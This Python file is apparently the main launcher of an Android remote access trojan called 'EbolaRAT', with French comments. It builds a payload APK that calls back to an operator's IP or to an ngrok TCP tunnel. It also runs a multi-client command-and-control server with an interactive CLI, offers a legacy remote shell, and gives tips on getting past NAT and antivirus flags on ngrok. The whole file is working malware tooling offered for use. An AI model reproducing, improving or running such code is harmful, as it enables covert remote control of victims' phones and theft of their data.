#!/usr/bin/python
# -*- coding: utf-8 -*-

from utils import *
import argparse
import errno
import sys
import platform
import socket
try:
    from pyngrok import ngrok, conf
except ImportError:
    # [FIX] pyngrok n'est necessaire que pour --ngrok ; ne plus bloquer le demarrage sinon
    ngrok = None
    conf = None

from multiclient_server import MultiClientServer, DEFAULT_HOST, DEFAULT_PORT

clearDirec()

#    ______        ___     ___     _____    ___    ____    ________
#   / ____/       / _ |   / _ |   / __ |  / _ |  / __ \  /  __  __/
#  / __/         / / / | / / / | | |_/ | / / / | | |_/ / /  / /  / /
# / /___        / /_/ | / /_/ | |  __  / /_/ | | _, _/ / / /__ 
#/_____/       \______/ \____/  |_| |_| \____/ |_| |_|  /_/  /____/
#                        - By stevolkov


parser = argparse.ArgumentParser(usage="%(prog)s [--build] [--shell] [-i <IP> -p <PORT> -o <apk name>] [--legacy] [--ngrok]")
parser.add_argument('--build', help='For Building the apk', action='store_true')
parser.add_argument('--shell', help='For getting the Interpreter (multi-client by default)', action='store_true')
parser.add_argument('--legacy', help='Use legacy mono-client shell (get_shell)', action='store_true')
parser.add_argument('--ngrok', help='Expose le serveur multi-client via un tunnel TCP ngrok', action='store_true')
parser.add_argument('-i', '--ip', metavar="<IP>", type=str,
                    help='Build: IP/host du serveur. Shell: adresse locale d\'ecoute (defaut 0.0.0.0)')
parser.add_argument('-p', '--port', metavar="<Port>", type=str,
                    help='Build: port du serveur. Shell/ngrok: port local d\'ecoute (defaut 8888)')
parser.add_argument('-o', '--output', metavar="<Apk Name>", type=str, help='Enter the apk Name')
parser.add_argument('-icon', '--icon', help='Visible Icon', action='store_true')
parser.add_argument('--token', metavar="<TOKEN>", type=str,
                    help='Shared secret attendu dans hello (defaut: env EBOLARAT_TOKEN)')
args = parser.parse_args()


def _parse_port(value, default):
    try:
        port = int(value) if value else int(default)
        if port < 1 or port > 65535:
            raise ValueError("port hors plage 1..65535")
        return port
    except ValueError as e:
        print(stdOutput("error") + f"\033[1mPort invalide: {value} ({e})\033[0m")
        sys.exit(1)


def _print_bind_error(host, port, e):
    print(stdOutput("error") + f"\033[1mImpossible d'ecouter sur {host}:{port}: {e}\033[0m")
    code = getattr(e, "errno", None)
    if code in (errno.EADDRNOTAVAIL, 10049):
        print(stdOutput("info") +
              "Cette IP n'appartient pas a une interface locale (frequent sur un VPS "
              "derriere NAT). Ecoutez toutes les interfaces avec -i 0.0.0.0 "
              "(ou omettez -i).")
    elif code in (errno.EADDRINUSE, 10048):
        print(stdOutput("info") +
              "Port deja utilise : un autre serveur tourne peut-etre encore sur ce port.")
    elif code in (errno.EACCES, 10013):
        print(stdOutput("info") +
              "Acces refuse : port reserve (<1024) ou bloque par une politique locale.")


def _parse_ngrok_endpoint(public_url):
    """tcp://0.tcp.ngrok.io:12345 -> ('0.tcp.ngrok.io', '12345')."""
    url = (public_url or "").strip()
    if "://" in url:
        url = url.split("://", 1)[1]
    url = url.rstrip("/")
    if ":" not in url:
        raise ValueError(f"URL publique ngrok inattendue: {public_url!r}")
    host, port = url.rsplit(":", 1)
    if not host or not port.isdigit() or not (1 <= int(port) <= 65535):
        raise ValueError(f"URL publique ngrok inattendue: {public_url!r}")
    return host, port


def _ngrok_failure_message(exc):
    detail = str(exc)
    low = detail.lower()
    lines = [f"\033[1mTunnel ngrok impossible: {detail}\033[0m"]
    auth_issue = any(k in low for k in ("4018", "authtoken", "authentication",
                                         "unauthorized", "account"))
    if auth_issue:
        lines.append("Configurez votre authtoken ngrok : compte gratuit sur "
                     "https://dashboard.ngrok.com/get-started/your-authtoken puis "
                     "'ngrok config add-authtoken <TOKEN>' ou variable d'environnement "
                     "NGROK_AUTHTOKEN.")
    if not auth_issue and any(k in low for k in ("ngrok", "install", "download", "path",
                                                 "winerror", "permission", "virus",
                                                 "quarantine")):
        lines.append("Verifiez que l'agent ngrok est installe et non bloque par "
                     "l'antivirus (Defender classe parfois ngrok.exe en PUA) : "
                     "https://ngrok.com/download.")
    lines.append("Alternative sans ngrok : ouvrir/forwarder un port TCP vers le serveur.")
    return "\n".join(stdOutput("error") + line for line in lines)


def _start_ngrok_tcp(local_port):
    if ngrok is None or conf is None:
        print(stdOutput("error") +
              "\033[1mpyngrok requis pour --ngrok : pip install pyngrok\033[0m")
        sys.exit(1)
    try:
        conf.get_default().monitor_thread = False
        tunnel = ngrok.connect(str(local_port), "tcp")
        host, public_port = _parse_ngrok_endpoint(tunnel.public_url)
        return tunnel, host, public_port
    except Exception as e:
        print(_ngrok_failure_message(e))
        sys.exit(1)


def _close_ngrok(tunnel):
    if tunnel is None or ngrok is None:
        return
    try:
        if getattr(tunnel, "public_url", None):
            ngrok.disconnect(tunnel.public_url)
    except Exception:
        pass
    try:
        ngrok.kill()
    except Exception:
        pass


def _serve_with_ngrok(local_port, token, apk_output=None, icon=None, build_apk=False):
    """Demarre le serveur multi-client local + tunnel TCP ngrok et lance le CLI.
    Le tunnel (et le serveur) restent actifs pendant toute la session CLI."""
    host = "0.0.0.0"
    server = MultiClientServer(host=host, port=local_port, auth_token=token)
    try:
        server.start()
    except OSError as e:
        _print_bind_error(host, local_port, e)
        sys.exit(1)
    tunnel = None
    try:
        tunnel, public_host, public_port = _start_ngrok_tcp(local_port)
        print(stdOutput("success") +
              f"Tunnel ngrok TCP actif : {public_host}:{public_port} -> local {host}:{local_port}")
        if build_apk:
            print(stdOutput("info") +
                  f"Compilation de l'APK pour {public_host}:{public_port}...")
            if not build(public_host, public_port, apk_output, False, None, icon, token=token):
                print(stdOutput("error") + "\033[1mEchec compilation APK\033[0m")
                sys.exit(1)
            print(stdOutput("info") +
                  "Tunnel maintenu actif : l'APK ne fonctionnera que tant que ce processus tourne "
                  "(l'adresse gratuite ngrok change a chaque lancement).")
        else:
            print(stdOutput("info") +
                  f"Compilez l'APK pour ce tunnel : python ebolarat.py --build -i {public_host} "
                  f"-p {public_port} -o app.apk -icon")
            if token:
                print(stdOutput("info") +
                      "Ajoutez --token <meme_token> a la commande de build (auth active).")
        print(stdOutput("info") + "Tapez 'help' pour les commandes serveur, Ctrl+C pour arreter.")
        try:
            server.cli_loop()
        except KeyboardInterrupt:
            print("\n" + stdOutput("info") + "Arret demande par l'utilisateur")
    finally:
        server.stop()
        _close_ngrok(tunnel)


if float(platform.python_version()[:3]) < 3.6 and float(platform.python_version()[:3]) > 3.8:
    print(stdOutput("error") + "\033[1mPython version should be between 3.6 to 3.8")
    sys.exit()

ngrok_served = False

if args.build:
    icon = True if args.icon else None
    if args.ngrok:
        # [FIX] mode multi-client : tunnel TCP ngrok + serveur local + CLI dans le meme processus.
        # L'APK est compile vers l'hote public ngrok (hostname resolu par Android, pas par nous).
        local_port = _parse_port(args.port, DEFAULT_PORT)
        ngrok_served = True
        _serve_with_ngrok(local_port, args.token, apk_output=args.output, icon=icon, build_apk=True)
    else:
        if args.ip and args.port:
            if not build(args.ip, args.port, args.output, False, None, icon, token=args.token):
                sys.exit(1)
        else:
            print(stdOutput("error") + "\033[1mArguments Missing")

if args.shell and not ngrok_served:
    if args.legacy:
        if args.ip and args.port:
            print(stdOutput("warning") + "\033[1mMode legacy mono-client active\033[0m")
            get_shell(args.ip, args.port)
        else:
            print(stdOutput("error") + "\033[1mArguments Missing\033[0m")
    else:
        # [FIX] en mode multi-client, -i est l'adresse locale d'ecoute : par defaut
        # 0.0.0.0 (toutes interfaces, necessaire sur un VPS derriere NAT) et port 8888.
        host = args.ip if args.ip else DEFAULT_HOST
        port = _parse_port(args.port, DEFAULT_PORT)
        if args.ngrok:
            # [FIX] tunnel TCP ngrok : ecoute en local et expose via ngrok (aucun port a ouvrir).
            _serve_with_ngrok(port, args.token, build_apk=False)
        else:
            server = MultiClientServer(host=host, port=port, auth_token=args.token)
            try:
                server.start()
            except OSError as e:
                _print_bind_error(host, port, e)
                sys.exit(1)
            try:
                server.cli_loop()
            except KeyboardInterrupt:
                print("\n" + stdOutput("info") + "Arret demande par l'utilisateur")
            finally:
                server.stop()
